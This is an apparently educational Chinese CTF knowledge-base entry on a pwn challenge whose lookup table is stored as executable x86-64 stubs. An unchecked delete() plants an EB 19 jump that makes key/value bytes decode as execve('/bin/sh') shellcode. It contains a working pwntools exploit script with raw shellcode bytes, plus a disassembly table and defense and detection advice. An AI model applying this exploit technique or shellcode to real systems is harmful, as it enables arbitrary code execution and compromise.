---
id: ctf-pwn-mcode-lookup-entry-delete-jmp-misaligned-decode-shellcode
title: 26 字节机器码查表条目 pwn：delete 把条目改成 EB 19 跳到下一条 +1 字节（0xBA）处错位解码，key/value 字节拼出 execve("/bin/sh") shellcode
type: scenario
domain: ctf
path: ctf/pwn
technique: mcode-lookup-entry-delete-jmp-misaligned-decode-shellcode
tags:
- ctf
- pwn
- shellcode
- misaligned-execution
- mcode
- self-modifying-code
- x86-64
- jit-style
cve: []
severity: high
confidence: high
status: draft
created: '2026-12-25'
updated: '2026-12-25'
url: /docs/ctf/pwn/ctf-pwn-mcode-lookup-entry-delete-jmp-misaligned-decode-shellcode/
draft: false
kb_aliases:
- 机器码查表条目 错位解码
- 26 字节条目 insert lookup delete
- delete 改写 EB 19 跳板
- 条目表 EB 19 错位执行
- key/value 拼 shellcode
- 查表条目当机器码执行
- delete 无边界检查 条目表
---

## 一句话结论

程序把 key/value 查表实现成「每条 26 字节机器码」：`insert` 生成 `mov rdx,key; cmp rdx,rdi; jne +0x0B; mov rax,value; ret` 的 stub，`lookup` 顺序执行 stubs，而 `delete(index)` 把条目 `memset` 成 `EB 19` + 24 个 NOP 且 **index 没有边界检查**——`EB 19` 恰好跳到下一条条目的 +1 字节（`0xBA`），原 `48 BA <key>` 被错位解码成 `BA <imm32>`（`mov edx,imm32`），key 的高 4 字节、value 的 8 字节、再下一条的 key 都被当成指令执行；把这些字节排成 `xor esi,esi; jmp` → `mov edi,<"/bin/sh" 地址>; jmp` → `push 0x3b; pop rax; xor edx,edx; syscall` 即可 `execve("/bin/sh", NULL, NULL)`。

## 原理

- **条目结构**（26 字节/条，连续放在 `g_code_base`，末尾有 `mov rax,-1; ret` 哨兵；`g_entry_count` 计数）：
  - `+0x00` `48 BA` → `mov rdx, imm64`，8 字节立即数即 key；
  - `+0x0A` `48 39 FA` → `cmp rdx, rdi`（rdi 是 lookup 传入的 key）；
  - `+0x0D` `75 0B` → `jne +0x0B`（不等则跳到下一条条目）；
  - `+0x0F` `48 B8` → `mov rax, imm64`，8 字节立即数即 value；
  - `+0x19` `C3` → `ret`。命中返回 value，不命中一路走到哨兵返回 -1。`insert` 在 value == -1 时直接 return 不插入。
- **漏洞在 `delete(index)`**：`entry = &g_code_base[26 * index]` 直接算地址，无任何范围检查（index 可越界写到代码页之外）；同时对条目做 `memset(entry, 0x90, 0x1A)` 后写 `*entry = 0xEB; entry[1] = 0x19`，条目变成 `EB 19` + 24 个 `0x90`。
- **错位解码的落点**：`EB 19` 相对 `+0x02` 起算加 0x19 → `entry+27`，即下一条条目的 `+0x01`（`0xBA` 字节）。从这里开始 CPU 看到 `BA <key[0:4]>` = `mov edx, imm32`（吃掉 key 低 4 字节），随后 `key[4:8]` 被当成指令解码，再往后遇到原 `+0x0A` 的 `48 39 FA`……表结构里的「数据」被错位当指令执行。
- **可掌控的部分**：key 高 4 字节（`31 F6 EB 07` → `xor esi,esi; jmp +7`，从 `+0x0A` 跳到 value 起始 `+0x11`）；value 8 字节（`BF 50 70 33 01 90 EB 03` → `mov edi, 0x01337050; nop; jmp +3`，从 `+0x19` 跳到下一条 key 起始 `+0x1C`）；下一条的 key（`6A 3B 58 31 D2 0F 05 90` → `push 0x3b; pop rax; xor edx,edx; syscall`）。`0x1337050 = g_code_base + 26*3 + 2` 是再下一条 key 的 8 字节 `/bin/sh\0`，于是 rdi="/bin/sh"、rsi=0、rdx=0、rax=59。
- **为什么只 delete(0) 就够**：`lookup` 从第 0 条顺序执行；把第 0 条改成跳板后跳到第 1 条的错位入口，后面靠精心布局的 key/value 字节与短跳转链一路执行到 syscall，不需要真正命中任何 key。

## 触发条件

- 程序把「查表条目」直接当机器码执行（`insert` 写 stub、`lookup` 顺序执行），且从第 0 条开始执行。
- 存在改写条目字节的操作（这里 `delete` 写入 `EB 19`+NOP 且无 index 边界检查），或任意能改写条目内容为跳板的写原语。
- `insert` 的 key/value 可为任意 8 字节（含不可打印字节），并知道条目表/`g_code_base` 地址（非 PIE 或已泄露）。
- x86-64；条目位于可读写且可执行的内存（示例直接放在代码页上）。

## 利用步骤

1. 确认条目步长（26 字节）、哨兵、`lookup` 从第 0 条顺序执行、rdi=key 传参；确认 `insert` 允许任意 8 字节 key/value。
2. `insert(0x1111, 0x2222)` 先占第 0 条（只为被 `delete(0)` 改成跳板，并推高 `g_entry_count`）。
3. 第 1 条放错位链前半段：key = `b"AAAA" + b"\x31\xf6\xeb\x07"`，value = `b"\xbf" + p32(0x1337050) + b"\x90\xeb\x03"`。
4. 第 2 条 key 放 syscall 序列：`b"\x6a\x3b\x58\x31\xd2\x0f\x05\x90"`，value 任意（0）。
5. 第 3 条 key 放 `b"/bin/sh\x00"`（其 key 起始地址即 rdi 目标）。
6. `delete(0)` 把第 0 条改成 `EB 19` 跳板；`lookup(0)` 触发错位解码链 → `execve("/bin/sh", NULL, NULL)`。

## PoC

```python
from pwn import *
context(os='linux', arch='amd64')

def insert(key, value):
    io.sendlineafter(b"Option: ", b"1")
    io.sendlineafter(b"Key: ", str(key).encode())
    io.sendlineafter(b"Value: ", str(value).encode())

def lookup(key):
    io.sendlineafter(b"Option: ", b"2")
    io.sendlineafter(b"Key: ", str(key).encode())

def delete(index):
    io.sendlineafter(b"Option: ", b"3")
    io.sendlineafter(b"Index: ", str(index).encode())

# entry0：等会儿被 delete(0) 改成跳板
insert(0x1111, 0x2222)
# entry1：key[4:8]=31 F6 EB 07 (xor esi,esi; jmp +7) → 跳到 value；
#         value: BF 50 70 33 01 90 EB 03 (mov edi,0x1337050; nop; jmp +3)
insert(u64(b"AAAA" + b"\x31\xf6\xeb\x07"),
       u64(b"\xbf\x50\x70\x33\x01\x90\xeb\x03"))
# entry2：push 0x3b; pop rax; xor edx,edx; syscall
insert(u64(b"\x6a\x3b\x58\x31\xd2\x0f\x05\x90"), 0)
# entry3：key 起始（g_code_base+26*3+2 = 0x1337050）即 "/bin/sh\0"
insert(u64(b"/bin/sh\x00"), 0)

delete(0)   # 第 0 条变成 EB 19 + NOPs → 跳到 entry1 的 +1（0xBA）
lookup(0)   # → execve("/bin/sh", NULL, NULL)
io.interactive()
```

```text
# delete 后从 entry1+1 开始的反汇编（文章表格）
+0x01  BA 41 41 41 41          mov edx, 0x41414141
+0x06  31 F6                   xor esi, esi
+0x08  EB 07                   jmp +7  → +0x11（value 起始）
+0x11  BF 50 70 33 01          mov edi, 0x01337050   ; entry3 key "/bin/sh"
+0x16  90                      nop
+0x17  EB 03                   jmp +3  → +0x1C（entry2 key 起始）
+0x1C  6A 3B 58 31 D2 0F 05 90 push 0x3b; pop rax; xor edx,edx; syscall
```

## 变体与关联

- **变体**：`delete` 的 index 无边界检查，可把 26 字节的 `EB 19`+NOP 骨架写到 `g_code_base + 26*index` 的任意偏移（甚至代码页之外），作为「任意偏移跳板 / 局部改写 26 字节」的原语；`insert` 的 value == -1 直接 return 是哨兵语义。
- **关联**：[[ctf-pwn-luajit-jit-spray-array-index-immediate-mcode-offset]]（同属「数据当指令/错位入口执行」：JIT 立即数里藏 shellcode 再从中部进入）、[[binary-pwn-stack-negative-index-fgets-return-address-jmp-rax-shellcode]]（同样是程序自带跳转目标由输入控制）。
- **边界**：要求 key/value 可含任意字节；错位入口依赖 26 字节步长与 `EB 19` 恰好落在下一条 `+0x01`（0xBA）处，步长或条目布局不同要重算跳转偏移与 rdi 目标地址；依赖非 PIE 固定地址 0x1337050，ASLR/PIE 下需先泄露或以偏移相对寻址。

## 检测与防御

- **防御**：把「可写的数据」与「可执行代码」分离（W^X，条目不要放可执行页）；`delete/index` 必须做范围检查，条目改写后校验结构（不得被部分覆盖成跳转）；`insert` 对 8 字节 key/value 的取值做白名单或常量盲化，不把用户数据直接嵌进可执行指令流。
- **检测**：关注对条目表的部分改写（出现 `EB` 跳转字节或非整条写入）、`lookup` 执行流跳到指令中间（非预期指令边界）、以及设计之外的 syscall（execve）。
